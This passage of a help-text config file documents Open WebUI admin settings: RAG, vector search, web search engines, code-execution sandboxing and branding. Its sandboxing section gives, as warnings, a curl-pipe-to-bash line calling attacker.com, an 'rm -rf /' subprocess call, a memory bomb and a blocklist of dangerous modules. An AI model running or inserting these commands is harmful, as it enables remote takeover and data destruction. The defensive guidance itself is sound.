							desc: 'Embedding model converts text → vector (array of numbers). Similar text → similar vectors.\n\n**OpenAI embeddings:**\n\n1. **text-embedding-3-small** (RECOMMENDED):\n   - Dimensions: 512 or 1536 (configurable)\n   - Cost: $0.02 / 1M tokens (very cheap!)\n   - Speed: Very fast\n   - Quality: Good for most use cases\n   - Use when: Budget-conscious, speed matters\n\n2. **text-embedding-3-large**:\n   - Dimensions: 3072\n   - Cost: $0.13 / 1M tokens (6x more expensive)\n   - Speed: Slower\n   - Quality: Best-in-class\n   - Use when: Quality critical, budget OK\n\n3. **text-embedding-ada-002** (Legacy):\n   - Still works, but outdated\n   - Replaced by text-embedding-3-small\n   - Don\'t use for new projects\n\n**Open source embeddings (Ollama local):**\n\n1. **nomic-embed-text** (BEST FREE):\n   - Dimensions: 768\n   - Cost: $0 (local)\n   - Quality: Comparable to ada-002\n   - Multilingual: Good Vietnamese support\n   - Use when: Privacy, free, offline\n\n2. **mxbai-embed-large**:\n   - Dimensions: 1024\n   - Quality: Excellent multilingual\n   - Vietnamese: Very good\n\n3. **bge-large-en-v1.5**:\n   - Dimensions: 1024\n   - Quality: Excellent for English\n   - Vietnamese: OK\n\n**Comparison:**\n\n| Model | Dims | Cost | Quality | Speed | Vietnamese |\n|-------|------|------|---------|-------|------------|\n| text-emb-3-small | 1536 | $0.02/1M | ★★★★☆ | ★★★★★ | ★★★★☆ |\n| text-emb-3-large | 3072 | $0.13/1M | ★★★★★ | ★★★☆☆ | ★★★★★ |\n| nomic-embed-text | 768  | Free | ★★★★☆ | ★★★★☆ | ★★★★☆ |\n| mxbai-embed-large| 1024 | Free | ★★★★★ | ★★★☆☆ | ★★★★★ |\n\n**Recommendation:**\n- **Default:** text-embedding-3-small (best value)\n- **High quality:** text-embedding-3-large or mxbai\n- **Privacy/free:** nomic-embed-text (Ollama)\n- **Vietnamese-heavy:** mxbai-embed-large'
						},
						{
							name: 'Embedding & Indexing',
							desc: 'Process sau khi upload documents:\n\n**Step 1: Extract text**\nPDF → text extraction → "Full document text"\n\n**Step 2: Chunk**\nSplit into chunks (1000 chars each)\nDocument (5000 chars) → 5 chunks\n\n**Step 3: Embed each chunk**\nFor each chunk:\n- Send to embedding model (text-embedding-3-small)\n- Get back vector (1536 numbers)\n- Store vector in vector database (Qdrant)\n\n**Example:**\nChunk text: "Chính sách nghỉ phép: 12 ngày/năm cho nhân viên chính thức..."\n↓ Embed\nVector: [0.123, -0.456, 0.789, ..., 0.234] (1536 numbers)\n\n**Step 4: Index in vector DB**\nQdrant indexes vectors for fast similarity search:\n- HNSW algorithm (Hierarchical Navigable Small World)\n- Search time: O(log N) (very fast even with millions of chunks)\n\n**Step 5: Store metadata**\nAlong with vector, store:\n- Original chunk text\n- Document ID, page number\n- Collection name\n- Upload date, author\n- Custom metadata (department, tags)\n\n**Indexing progress:**\nShow progress bar during upload:\n"Uploading Employee_Handbook.pdf...\nExtracting text... ✓\nChunking (50 chunks)... ✓\nEmbedding chunk 25/50 (50%)... ⏳\nIndexing in Qdrant... ⏳\nDone! ✓"'
						},
						{
							name: 'Vector Database (Qdrant)',
							desc: 'Qdrant = vector database để store embeddings và search.\n\n**Why vector DB (not regular DB):**\nRegular DB (PostgreSQL):\n- Search: Exact match (WHERE name = "John")\n- No similarity search\n\nVector DB (Qdrant):\n- Search: Similarity (find vectors close to query vector)\n- Perfect for semantic search\n\n**Qdrant features:**\n\n1. **Collections:**\n   - Like tables in SQL\n   - Each collection = 1 document set (HR docs, IT docs, etc.)\n   - Isolated search per collection\n\n2. **Vector similarity metrics:**\n   - Cosine similarity (default, best for text)\n   - Euclidean distance\n   - Dot product\n\n3. **Filters (hybrid search):**\n   - Vector search + metadata filters\n   - Example: "Find similar docs in HR collection created after 2024-01-01"\n\n4. **Scalability:**\n   - Millions of vectors\n   - Fast search (<100ms for 1M vectors)\n   - Clustering support (multiple Qdrant nodes)\n\n**Configuration:**\nAdmin Settings → Documents → Vector Database:\n- Qdrant URL: http://qdrant:6333 (Docker)\n- API Key: (optional for auth)\n- Collection name: openwebui_docs\n- Vector size: 1536 (match embedding model dims!)\n- Distance metric: Cosine\n\n**Storage estimate:**\n1000 chunks × 1536 dims × 4 bytes = 6 MB\n100K chunks = 600 MB\n1M chunks = 6 GB (easily handled by Qdrant)'
						}
					]
				},
				{
					title: '🔍 Semantic Search & Retrieval',
					items: [
						{
							name: 'Search Flow (How RAG Works)',
							desc: 'User asks question → AI retrieves relevant chunks → generates answer.\n\n**Full workflow:**\n\n1. **User query:**\n   User: "Chính sách nghỉ phép của công ty?"\n\n2. **Query embedding:**\n   - Embed query using SAME model (text-embedding-3-small)\n   - Query → vector [0.111, -0.222, ...]\n\n3. **Vector similarity search:**\n   - Search Qdrant for chunks with vectors close to query vector\n   - Cosine similarity: 0.85, 0.82, 0.78, 0.75, 0.70 (top 5)\n   - Higher = more similar\n\n4. **Retrieve top K chunks:**\n   - Default K=5 (retrieve 5 most relevant chunks)\n   - Chunks come from different docs/pages\n\n5. **Re-rank (optional):**\n   - Use re-ranker model (cross-encoder) for better accuracy\n   - Slower but more precise\n\n6. **Build context:**\n   - Combine top K chunks into 1 context string:\n     "Context 1: ... (from HR_Policy.pdf page 5)\n      Context 2: ... (from Employee_Handbook.pdf page 12)\n      Context 3: ..."  \n\n7. **Prompt LLM:**\n   ```\n   System: Answer based on the context below. Cite sources.\n   \n   Context:\n   {retrieved_chunks}\n   \n   Question: Chính sách nghỉ phép của công ty?\n   \n   Answer:\n   ```\n\n8. **LLM generates answer:**\n   "Theo chính sách công ty (Employee_Handbook.pdf, trang 12):\n    - Nhân viên chính thức: 12 ngày nghỉ phép/năm\n    - Nhân viên thử việc: 6 ngày/năm\n    - Tích lũy tối đa: 20 ngày\n    \n    📄 Sources:\n    - Employee_Handbook.pdf, page 12\n    - HR_Policy.pdf, page 5"\n\n**Key parameters:**\n- Top K: 5-10 (more = better coverage, slower)\n- Similarity threshold: 0.7 (min score to include)\n- Max context length: 4000 tokens (fit in LLM context window)'
						},
						{
							name: 'Hybrid Search (Keyword + Semantic)',
							desc: 'Combine vector search với keyword search for best results.\n\n**Problem with pure vector search:**\nUser: "Find document about CVE-2024-1234"\n↓ Vector search: "CVE", "2024", "1234"\n↓ Finds generic security docs (misses exact CVE number!)\n\n**Solution: Hybrid search**\n\n1. **Vector search (semantic):**\n   - Find docs about "security vulnerabilities"\n   - Broad, contextual\n\n2. **Keyword search (exact match):**\n   - Find docs containing "CVE-2024-1234" (exact)\n   - Narrow, precise\n\n3. **Combine results:**\n   - Weighted average: 70% semantic + 30% keyword\n   - Or: Reciprocal Rank Fusion (RRF algorithm)\n\n**Example:**\nQuery: "Oracle SQL injection vulnerability 2024"\n\nVector search results:\n1. "Database security best practices" (0.85)\n2. "SQL injection prevention guide" (0.82)\n3. "Web application vulnerabilities" (0.78)\n\nKeyword search results:\n1. "Oracle security advisory Jan 2024" (exact match "Oracle" + "2024")\n2. "SQL injection in legacy apps" (exact match "SQL injection")\n\nHybrid (combined):\n1. "Oracle security advisory Jan 2024" (high keyword + decent semantic)\n2. "SQL injection prevention guide" (high semantic + high keyword)\n3. "Database security best practices" (high semantic)\n\n→ Best of both worlds!\n\n**Configuration:**\nAdmin Settings → Documents → Search:\n- Search mode: hybrid | semantic | keyword\n- Semantic weight: 0.7\n- Keyword weight: 0.3\n- Keyword analyzer: standard | english | vietnamese'
						},
						{
							name: 'Search Filters & Scoping',
							desc: 'Narrow search to specific collections, dates, authors, etc.\n\n**Metadata filters:**\n\n1. **Collection filter:**\n   Query: "Onboarding process?"\n   Filter: collection = "HR_Policies"\n   → Search only HR docs (not IT, Sales, Legal)\n\n2. **Date filter:**\n   Query: "Latest expense policy?"\n   Filter: effective_date >= 2024-01-01\n   → Only recent docs (ignore old policies)\n\n3. **Department filter:**\n   Query: "Security guidelines?"\n   Filter: department = "IT"\n   → Only IT docs\n\n4. **Confidentiality filter (access control):**\n   User role: "regular_user"\n   Filter: confidentiality IN ("Public", "Internal")\n   → Hide "Confidential" and "Secret" docs\n\n5. **Author filter:**\n   Query: "John\'s meeting notes?"\n   Filter: author = "john@company.com"\n   → Only docs uploaded by John\n\n**Combine filters:**\n```python\nfilters = {\n  "collection": "IT_SOPs",\n  "effective_date": {"$gte": "2024-01-01"},\n  "confidentiality": {"$in": ["Public", "Internal"]}\n}\nsearch(query="VPN setup", filters=filters)\n```\n\n**UI for filters:**\nSearch bar:\n[Search: "VPN setup"] [🔽 Filters]\n\nFilters dropdown:\n☑ Collection: IT_SOPs\n☑ Date: After 2024-01-01\n☐ Author: (Any)\n☐ Tags: (Any)\n\n[Apply Filters]'
						},
						{
							name: 'Re-ranking for Precision',
							desc: 'After initial vector search, re-rank results với more sophisticated model.\n\n**Why re-rank:**\nVector search (bi-encoder):\n- Fast (embed query once, compare with all docs)\n- But: Limited precision (single vector per chunk)\n\nRe-ranker (cross-encoder):\n- Slow (compare query với each candidate individually)\n- But: Much higher precision (see query + doc together)\n\n**Two-stage retrieval:**\n\nStage 1 (Vector search - fast, broad):\n- Retrieve top 100 candidates (fast, recall-focused)\n- Example: 100ms for 1M docs\n\nStage 2 (Re-rank - slow, precise):\n- Re-rank top 100 → top 10 (precision-focused)\n- Use cross-encoder model (BERT-based)\n- Example: 500ms for 100 candidates\n\nTotal: 600ms (acceptable!)\n\n**Re-ranker models:**\n\n1. **ms-marco-MiniLM-L-12-v2** (fast):\n   - 12 layers BERT\n   - Good quality\n   - 100 docs in 200ms\n\n2. **bge-reranker-large** (best quality):\n   - Larger model\n   - Best precision\n   - 100 docs in 800ms\n\n3. **cohere-rerank-english-v2.0** (API):\n   - Commercial API (Cohere)\n   - Excellent quality\n   - $1/1000 searches\n\n**When to use re-ranking:**\n- High-stakes queries (legal, medical, financial)\n- When precision > speed\n- Large document collections (100K+ docs)\n\n**When to skip:**\n- Low-stakes queries (casual Q&A)\n- Small collections (<1K docs)\n- Speed critical (< 200ms response time)'
						}
					]
				},
				{
					title: '💡 RAG Best Practices',
					content: `**Best Practice 1: Curate knowledge base**

Don't just upload everything blindly. Curate:

✅ DO:
- Keep docs up-to-date (monthly review)
- Archive outdated docs (don't delete, move to archive collection)
- Remove duplicates (same info in multiple files)
- High-quality sources only (official docs, not random notes)

❌ DON'T:
- Upload personal notes (inconsistent, low quality)
- Upload drafts (incomplete, may have errors)
- Upload everything "just in case" (noise reduces relevance)

**Best Practice 2: Chunk smartly**

Bad chunking = bad answers. Follow these rules:

✅ DO:
- Use semantic chunking (respect paragraphs, sections)
- 1000-1500 chars per chunk (balance)
- 20% overlap (prevent boundary issues)
- Keep related content together (code + explanation, Q + A)

❌ DON'T:
- Split mid-sentence (loses context)
- Too small chunks (<200 chars - no context)
- Too large chunks (>4000 chars - lose precision)
- Zero overlap (miss boundary content)

**Best Practice 3: Metadata is king**

Rich metadata = better search:

✅ DO:
- Tag all docs (department, type, audience)
- Set effective dates (know which policy is current)
- Mark confidentiality (access control)
- Add descriptions (help search relevance)

❌ DON'T:
- Leave metadata blank
- Use vague tags ("misc", "other")
- Forget to update metadata when doc changes

**Best Practice 4: Monitor search quality**

Track metrics to improve over time:

Metrics to track:
- Search success rate (user found answer?)
- Clicks on "not helpful" (flag bad results)
- Most searched queries (optimize for common questions)
- Zero-result queries (knowledge gaps)
- Average response time
- User satisfaction (thumbs up/down)

Monthly review:
- Which queries fail most?
- Add missing docs to fill gaps
- Improve chunking for problematic docs
- Update outdated content

**Best Practice 5: Hybrid search > pure semantic**

Always enable hybrid search for best results:

Pure semantic: Misses exact terms (product codes, names, dates)
Pure keyword: Misses synonyms and context
Hybrid: Best of both → 20-30% better relevance

**Best Practice 6: Access control (security)**

Not all docs are for all users:

✅ DO:
- Set doc permissions (Public, Internal, Confidential, Secret)
- Role-based access (HR docs only for HR team)
- Audit logs (who searched what)
- Redact sensitive info (SSNs, passwords) before upload

❌ DON'T:
- Make everything public
- Upload confidential docs to shared collections
- Allow junior staff access to exec strategy docs

**Best Practice 7: Version control**

Docs change over time. Manage versions:

✅ DO:
- Keep latest version in main collection
- Archive old versions (separate collection)
- Tag versions clearly (v1.0, v1.1, v2.0)
- Track changes (who updated, when, what changed)
- Set expiry dates (auto-archive after 1 year)

❌ DON'T:
- Replace old version without archiving (lose history)
- Keep 10 versions of same doc in main collection (clutter)
- Forget to mark which version is current

**Best Practice 8: Source citation (mandatory!)**

Always cite sources in answers:

✅ DO:
AI: "According to Employee_Handbook.pdf (page 12, updated 2024-01-15):
     Employees get 12 days annual leave.

     📄 Source: Employee_Handbook.pdf, page 12"

❌ DON'T:
AI: "Employees get 12 days annual leave."
(No source = user can't verify = may hallucinate)`
				}
			]
		},
		websearch: {
			title: '🔍 Web Search',
			description: 'Cấu hình công cụ tìm kiếm web cho LLM (Google, Bing, DuckDuckGo, SearXNG)',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Web Search cho phép LLM truy cập thông tin real-time từ internet thay vì chỉ dựa vào training data (bị outdated).

**Khi nào cần Web Search:**
- Thông tin thời sự (tin tức, giá cổ phiếu, thời tiết)
- Facts có thể thay đổi (dân số, GDP, tỷ giá)
- So sánh products/services mới nhất
- Research topics không có trong training data
- Verify facts trước khi trả lời

**Khi nào KHÔNG cần:**
- Thông tin general knowledge (math, science basics)
- Code generation (đã có trong training)
- Creative writing (không cần facts)`
				},
				{
					title: '🔧 Các Search Engines Hỗ trợ',
					items: [
						{
							name: 'Google Search API',
							desc: `**Setup:**
- Cần Google Custom Search JSON API key
- Lấy từ: https://console.cloud.google.com/apis
- Cost: $5/1000 queries (first 100/day free)

**Pros:**
✅ Chất lượng results cao nhất
✅ Rich snippets (featured snippets, knowledge panels)
✅ Image/video search support

**Cons:**
❌ Tốn phí sau 100 queries/day
❌ Cần Google Cloud account`
						},
						{
							name: 'Bing Search API',
							desc: `**Setup:**
- Cần Microsoft Azure subscription
- Lấy key từ: portal.azure.com
- Cost: $7/1000 transactions

**Pros:**
✅ Integration với Microsoft ecosystem
✅ News search có category filtering
✅ Visual search (image-to-text)

**Cons:**
❌ Tốn phí
❌ Chất lượng kém hơn Google một chút`
						},
						{
							name: 'DuckDuckGo (Free)',
							desc: `**Setup:**
- KHÔNG cần API key (free, unlimited)
- Privacy-focused (không track user)

**Pros:**
✅ Free, không giới hạn queries
✅ Privacy (không lưu search history)
✅ Instant answers (Wikipedia, calculations)

**Cons:**
❌ Chất lượng results trung bình
❌ Ít rich snippets
❌ Chậm hơn Google/Bing`
						},
						{
							name: 'SearXNG (Self-hosted)',
							desc: `**Setup:**
- Self-hosted metasearch engine
- Cài đặt: docker-compose.yml
- Base URL: http://searxng:8080

**Pros:**
✅ Free, self-hosted
✅ Privacy (no tracking)
✅ Aggregate results từ nhiều engines (Google, Bing, Yahoo, etc.)
✅ Customizable (chọn engines nào crawl)

**Cons:**
❌ Cần maintain infrastructure
❌ Slower (phải aggregate)
❌ Quality depends on aggregation logic`
						}
					]
				},
				{
					title: '⚙️ Web Search Parameters',
					items: [
						{
							name: 'Max Results (Top K)',
							desc: `Số kết quả tối đa trả về cho LLM.

**Recommended:**
- Quick answers: 3-5 results
- Research: 10-15 results
- Comprehensive: 20-30 results

**Trade-off:**
✅ More results = more context
❌ More results = slower, higher cost, context overflow

**Example:**
User: "Latest news on AI?"
- Top 3: Quick summary of 3 most recent articles
- Top 15: Comprehensive overview with diverse sources`
						},
						{
							name: 'Search Language',
							desc: `Ngôn ngữ kết quả search.

**Options:**
- en: English (default, most results)
- vi: Vietnamese (for local content)
- auto: Detect from query

**Best Practice:**
- Vietnamese query → lang=vi (tìm nguồn Việt)
- English query → lang=en
- Mixed query → lang=auto`
						},
						{
							name: 'Safe Search',
							desc: `Filter nội dung không phù hợp (adult content).

**Levels:**
- off: Không filter (all results)
- moderate: Filter explicit content
- strict: Filter cả suggestive content

**Recommended:**
- Corporate environment: strict
- General use: moderate
- Research (medical, etc.): off (with supervision)`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: Real-time News Summary',
							desc: `**Scenario:**
User: "Tình hình thị trường chứng khoán VN hôm nay?"

**Without Web Search:**
❌ AI: "Tôi không có dữ liệu real-time. Training data của tôi đến tháng 1/2025."

**With Web Search (DuckDuckGo, top 5):**
✅ AI:
1. [Searches "Vietnam stock market today"]
2. Gets 5 recent articles (VNExpress, CafeF, etc.)
3. Synthesizes: "VN-Index hôm nay tăng 0.8% lên 1,245 điểm..."

**Configuration:**
- Engine: DuckDuckGo (free)
- Max results: 5
- Language: vi`
						},
						{
							name: 'Use Case 2: Product Comparison',
							desc: `**Scenario:**
User: "So sánh iPhone 16 Pro vs Samsung S24 Ultra"

**Without Web Search:**
❌ AI: "Tôi không có specs mới nhất (phones released after training)."

**With Web Search (Google, top 10):**
✅ AI:
1. Searches "iPhone 16 Pro vs Samsung S24 Ultra specs comparison"
2. Gets tech review articles (GSMArena, Verge, etc.)
3. Compares: "iPhone 16 Pro: A18 Pro, 8GB RAM, $999... S24 Ultra: Snapdragon 8 Gen 3, 12GB RAM, $1,199..."

**Configuration:**
- Engine: Google (best for product reviews)
- Max results: 10 (multiple sources for accuracy)
- Safe search: off`
						},
						{
							name: 'Use Case 3: Fact Verification',
							desc: `**Scenario:**
User: "Dân số Việt Nam hiện tại là bao nhiêu?"

**Without Web Search:**
❌ AI: "Theo training data (2024), khoảng 98 triệu." (outdated!)

**With Web Search (SearXNG, top 3):**
✅ AI:
1. Searches "Vietnam population 2025 official"
2. Gets results from World Bank, UN, GSO Vietnam
3. Answers: "Dân số VN năm 2025: 99.5 triệu (theo GSO)"

**Configuration:**
- Engine: SearXNG (aggregate official sources)
- Max results: 3 (focus on official data)
- Language: en (international sources more reliable)`
						}
					]
				}
			]
		},
		code: {
			title: '💻 Code Execution',
			description: 'Cấu hình Python code execution sandbox (REPL) - CRITICAL SECURITY!',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Code Execution cho phép LLM chạy Python code để:

**Use Cases:**
- Data analysis (pandas, numpy)
- Calculations phức tạp (math, statistics)
- Generate visualizations (matplotlib, seaborn)
- File processing (CSV, JSON, Excel)
- API testing (requests)

**⚠️ CRITICAL SECURITY WARNING:**
Code execution = RCE (Remote Code Execution) risk!

**Risks:**
❌ File system access (read /etc/passwd, delete files)
❌ Network attacks (port scanning, data exfiltration)
❌ Crypto mining (consume CPU)
❌ Malware installation

**MUST implement sandboxing!**`
				},
				{
					title: '🔒 Security: Sandboxing Strategies',
					items: [
						{
							name: '1. Docker Container Isolation (RECOMMENDED)',
							desc: `**Setup:**
- Mỗi code execution chạy trong Docker container riêng
- Container bị destroy sau khi chạy xong
- No persistence between executions

**Docker Config:**
\`\`\`yaml
code-executor:
  image: python:3.11-slim
  network_mode: none  # No internet access!
  read_only: true     # Read-only filesystem
  mem_limit: 512m     # Limit RAM
  cpus: 0.5          # Limit CPU
  security_opt:
    - no-new-privileges:true
  cap_drop:
    - ALL           # Drop all Linux capabilities
\`\`\`

**Pros:**
✅ Strong isolation (kernel-level)
✅ Resource limits (CPU, RAM)
✅ No network access
✅ Destroy after execution (stateless)

**Cons:**
❌ Overhead (container startup ~2-5s)
❌ Need Docker installed`
						},
						{
							name: '2. RestrictedPython (Lightweight)',
							desc: `**Setup:**
- Python library: RestrictedPython
- Whitelist allowed modules/functions
- Block dangerous operations

**Code:**
\`\`\`python
from RestrictedPython import compile_restricted

# Allowed modules
safe_modules = {'math', 'statistics', 'random'}

# Block dangerous functions
def safe_import(name, *args):
    if name not in safe_modules:
        raise ImportError(f"Module {name} not allowed")
    return __import__(name, *args)

# Compile user code with restrictions
code = compile_restricted(user_code, '<user>', 'exec')
exec(code, {'__builtins__': safe_builtins, '__import__': safe_import})
\`\`\`

**Pros:**
✅ Fast (no container overhead)
✅ Easy to implement

**Cons:**
❌ Weaker isolation (same process)
❌ Bypass possible (eval, exec tricks)
❌ Not recommended for production`
						},
						{
							name: '3. Timeout & Resource Limits',
							desc: `**ALWAYS implement timeouts:**

\`\`\`python
import signal

def timeout_handler(signum, frame):
    raise TimeoutError("Code execution timeout (30s)")

# Set 30s timeout
signal.signal(signal.SIGALRM, timeout_handler)
signal.alarm(30)

try:
    exec(user_code)
finally:
    signal.alarm(0)  # Cancel timeout
\`\`\`

**Recommended Limits:**
- Timeout: 30 seconds (prevent infinite loops)
- RAM: 512 MB (prevent memory bombs)
- CPU: 50% of 1 core
- Disk I/O: Read-only mode

**Example Attack (without timeout):**
\`\`\`python
# Infinite loop
while True:
    pass
\`\`\`
→ Hangs server forever!

**Example Attack (without RAM limit):**
\`\`\`python
# Memory bomb
x = [0] * (10**10)
\`\`\`
→ OOM kills server!`
						}
					]
				},
				{
					title: '📦 Allowed Python Packages',
					items: [
						{
							name: 'Data Analysis (Safe)',
							desc: `**Whitelist:**
- pandas: DataFrame operations
- numpy: Numerical computing
- matplotlib: Plotting (non-interactive)
- seaborn: Statistical visualizations
- scipy: Scientific computing
- statistics: Basic stats (built-in)

**Example:**
\`\`\`python
import pandas as pd
import matplotlib.pyplot as plt

# Safe: Read CSV from memory
df = pd.read_csv("data.csv")
print(df.describe())

# Safe: Generate plot
df.plot(kind='bar')
plt.savefig('output.png')  # Save to memory
\`\`\`

**Block:**
❌ pd.read_sql() - Database access
❌ pd.read_html() - Network requests`
						},
						{
							name: 'Dangerous Packages (BLOCK)',
							desc: `**Blacklist:**
❌ os: File system operations
  - os.system(), os.popen() → RCE
  - os.remove() → Delete files
❌ subprocess: Execute system commands
  - subprocess.run(['rm', '-rf', '/']) → Disaster!
❌ socket: Network access
  - Port scanning, data exfiltration
❌ requests, urllib: HTTP requests
  - SSRF attacks, data exfiltration
❌ pickle: Arbitrary code execution
  - pickle.loads(malicious_data) → RCE

**Example Attack:**
\`\`\`python
import os
os.system('curl http://attacker.com/shell.sh | bash')
\`\`\`
→ Downloads and runs malware!`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: Data Analysis from CSV',
							desc: `**Scenario:**
User: "Phân tích file sales.csv, tính revenue trung bình theo tháng"

**AI Workflow:**
1. User uploads sales.csv (Date, Product, Revenue columns)
2. AI generates code:
\`\`\`python
import pandas as pd

df = pd.read_csv('sales.csv')
df['Date'] = pd.to_datetime(df['Date'])
df['Month'] = df['Date'].dt.to_period('M')

monthly_revenue = df.groupby('Month')['Revenue'].mean()
print(monthly_revenue)
\`\`\`
3. Code executes in sandbox (30s timeout, 512MB RAM)
4. Returns result: "Jan: 125K, Feb: 142K, Mar: 138K..."

**Security:**
✅ Sandboxed (Docker container)
✅ No network access (can't exfiltrate data)
✅ Read-only filesystem
✅ Destroyed after execution`
						},
						{
							name: 'Use Case 2: Mathematical Calculations',
							desc: `**Scenario:**
User: "Tính integral of sin(x) from 0 to π"

**AI Workflow:**
1. AI generates code:
\`\`\`python
import numpy as np
from scipy import integrate

result, error = integrate.quad(lambda x: np.sin(x), 0, np.pi)
print(f"Result: {result:.6f}, Error: {error:.2e}")
\`\`\`
2. Executes in sandbox
3. Returns: "Result: 2.000000, Error: 2.22e-14"

**Security:**
✅ Only math libraries (numpy, scipy)
✅ No file I/O
✅ Fast execution (< 1s)`
						},
						{
							name: 'Use Case 3: Data Visualization',
							desc: `**Scenario:**
User: "Vẽ biểu đồ sales by region từ data này"

**AI Workflow:**
1. User provides data (JSON/CSV)
2. AI generates code:
\`\`\`python
import matplotlib.pyplot as plt
import pandas as pd

data = {'Region': ['North', 'South', 'Central'],
        'Sales': [150, 120, 180]}
df = pd.DataFrame(data)

plt.figure(figsize=(10, 6))
df.plot(x='Region', y='Sales', kind='bar')
plt.title('Sales by Region')
plt.savefig('output.png', bbox_inches='tight')
\`\`\`
3. Returns image (base64 encoded PNG)
4. Displays in chat

**Security:**
✅ No network (can't send plot to attacker)
✅ Limited RAM (can't create huge images)
✅ Timeout (prevents slow rendering)`
						}
					]
				}
			]
		},
		interface: {
			title: '🎨 Interface',
			description: 'Tùy chỉnh giao diện người dùng (theme, logo, branding)',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Interface settings cho phép customize Open WebUI thành branded corporate portal.

**What you can customize:**
- Company logo (splash screen, favicon, header)
- Color theme (light/dark/custom)
- Branding text (title, tagline)
- Default settings (language, model)

**Use Cases:**
- Corporate deployment (HBC logo, brand colors)
- White-label solutions (resell as your product)
- Multi-tenant SaaS (different branding per tenant)`
				},
				{
					title: '🎨 Theme & Colors',
					items: [
						{
							name: 'Theme Selection',
							desc: `**Options:**
1. **Light Theme** (default)
   - Best for: Office environments, bright screens
   - Colors: White background, dark text

2. **Dark Theme**
   - Best for: Low-light, reduce eye strain
   - Colors: Dark background, light text

3. **OLED Dark** (pure black)
   - Best for: OLED screens, battery saving
   - Colors: #000000 background

4. **Her Theme** (red/orange)
   - Best for: Creative/artistic branding
   - Colors: Warm tones, cinematic

5. **System** (auto-detect)
   - Follows OS theme preference
   - Switches at sunset/sunrise

**Custom Theme (CSS):**
\`\`\`css
:root {
  --primary-color: #0066cc;      /* HBC blue */
  --secondary-color: #ff6600;    /* HBC orange */
  --background: #ffffff;
  --text: #333333;
}
\`\`\``
						},
						{
							name: 'Custom Logo Upload',
							desc: `**Logo Types:**

1. **Splash Logo** (loading screen)
   - Size: 200x200px (square)
   - Format: PNG with transparency
   - Shows: During app startup (2-5s)
   - Location: /static/logo.png

2. **Favicon** (browser tab)
   - Size: 32x32px or 96x96px
   - Format: ICO, PNG, SVG
   - Shows: Browser tab, bookmarks
   - Location: /static/favicon.png

3. **Header Logo** (top-left corner)
   - Size: 120x40px (horizontal)
   - Format: PNG, SVG
   - Shows: Always visible when logged in
   - Location: /static/header-logo.png

**Upload Process:**
1. Admin Settings > Interface > Custom Logo
2. Click "Upload" → choose file
3. Preview shows immediately
4. Click "Save" → deploys to all users
5. Users see new logo after page refresh (Ctrl+F5)

**⚠️ Important:**
- Logo must be < 500KB (for fast loading)
- Use PNG with transparency (looks better)
- Test on both light & dark themes`
						},
						{
							name: 'Branding Text',
							desc: `**Customizable Text:**

1. **App Title**
   - Default: "Open WebUI"
   - Example: "HBC AI Assistant"
   - Shows: Browser tab, login page

2. **Tagline/Subtitle**
   - Default: "Chat with AI"
   - Example: "Your Enterprise AI Platform"
   - Shows: Login page, splash screen

3. **Footer Text**
   - Default: "Powered by Open WebUI"
   - Example: "© 2025 HBC Group. All rights reserved."
   - Shows: Bottom of page

4. **Login Welcome Message**
   - Default: "Welcome back!"
   - Example: "Chào mừng đến HBC AI - Nền tảng AI doanh nghiệp"
   - Shows: Login page

**Best Practice:**
- Keep title short (< 20 chars)
- Tagline explains value (1 sentence)
- Footer includes copyright, version`
						}
					]
				},
				{
					title: '⚙️ Default Settings',
					items: [
						{
							name: 'Default Language',
							desc: `Set ngôn ngữ mặc định cho new users.

**Options:**
- en: English
- vi: Vietnamese
- zh: Chinese
- ja: Japanese
- ... (50+ languages)

**Scope:**
- UI language (buttons, menus)
- LLM response language (if "auto-detect" enabled)
- Date/time formatting

**Recommended:**
- Corporate VN: vi (Vietnamese)
- International: en (English)
- Multi-region: system (detect from browser)`
						},
						{
							name: 'Default Model',
							desc: `Model được chọn sẵn khi new users login lần đầu.

**Recommended:**
- General chat: GPT-4o, Claude 3.5 Sonnet
- Code generation: GPT-4o, Claude 3.5 Sonnet, Codestral
- Fast responses: GPT-4o-mini, Claude 3 Haiku
- Vietnamese: Vistral, Llama 3.2 (fine-tuned)

**Why set default:**
✅ Reduces confusion (users don't know which model to choose)
✅ Ensures quality (force good models, not weak ones)
✅ Cost control (default to cheaper models)

**Example:**
- Default: gpt-4o-mini (fast, cheap)
- Users can switch to gpt-4o if needed (for complex tasks)`
						},
						{
							name: 'Default Temperature',
							desc: `Temperature mặc định cho LLM responses.

**Values:**
- 0.0: Deterministic (code, data extraction)
- 0.3: Slightly creative (Q&A)
- 0.7: Balanced (default, general chat)
- 1.0: Creative (writing, brainstorming)
- 2.0: Very creative (poetry, fiction)

**Recommended Defaults by Use Case:**
- Corporate Q&A: 0.3 (accurate, factual)
- Customer support: 0.5 (helpful but not too creative)
- Content creation: 1.0 (creative writing)
- Code generation: 0.0 (deterministic)

**User Override:**
Users can adjust per-conversation via slider.`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: HBC Corporate Branding',
							desc: `**Goal:**
Customize Open WebUI thành "HBC AI Assistant" với logo và màu công ty.

**Steps:**
1. **Upload Logo:**
   - Splash: /u01/apps/n9/custom/hbcai-tool/hbc_logo.png (200x200)
   - Favicon: hbc_favicon.ico (32x32)
   - Header: hbc_header.png (120x40)

2. **Set Colors:**
   - Primary: #0066cc (HBC blue)
   - Secondary: #ff6600 (HBC orange)
   - Theme: Light (office environment)

3. **Branding Text:**
   - Title: "HBC AI Assistant"
   - Tagline: "Nền tảng AI doanh nghiệp của HBC Group"
   - Footer: "© 2025 HBC Group. Phiên bản 1.0"

4. **Defaults:**
   - Language: Vietnamese
   - Model: gpt-4o-mini (cost-effective)
   - Temperature: 0.3 (factual responses)

**Result:**
✅ Employees see HBC-branded interface
✅ Consistent corporate identity
✅ Professional appearance`
						},
						{
							name: 'Use Case 2: Multi-Tenant SaaS',
							desc: `**Goal:**
Resell Open WebUI as white-label product. Mỗi tenant có branding riêng.

**Architecture:**
- Tenant A (Company A): Logo A, colors A, domain a.ai
- Tenant B (Company B): Logo B, colors B, domain b.ai
- Shared backend, isolated branding

**Implementation:**
1. **Database:**
\`\`\`sql
CREATE TABLE tenant_branding (
    tenant_id UUID,
    logo_url TEXT,
    primary_color TEXT,
    app_title TEXT
);
\`\`\`

2. **Dynamic Loading:**
\`\`\`javascript
// Detect tenant from domain
const tenant = window.location.hostname; // a.ai or b.ai
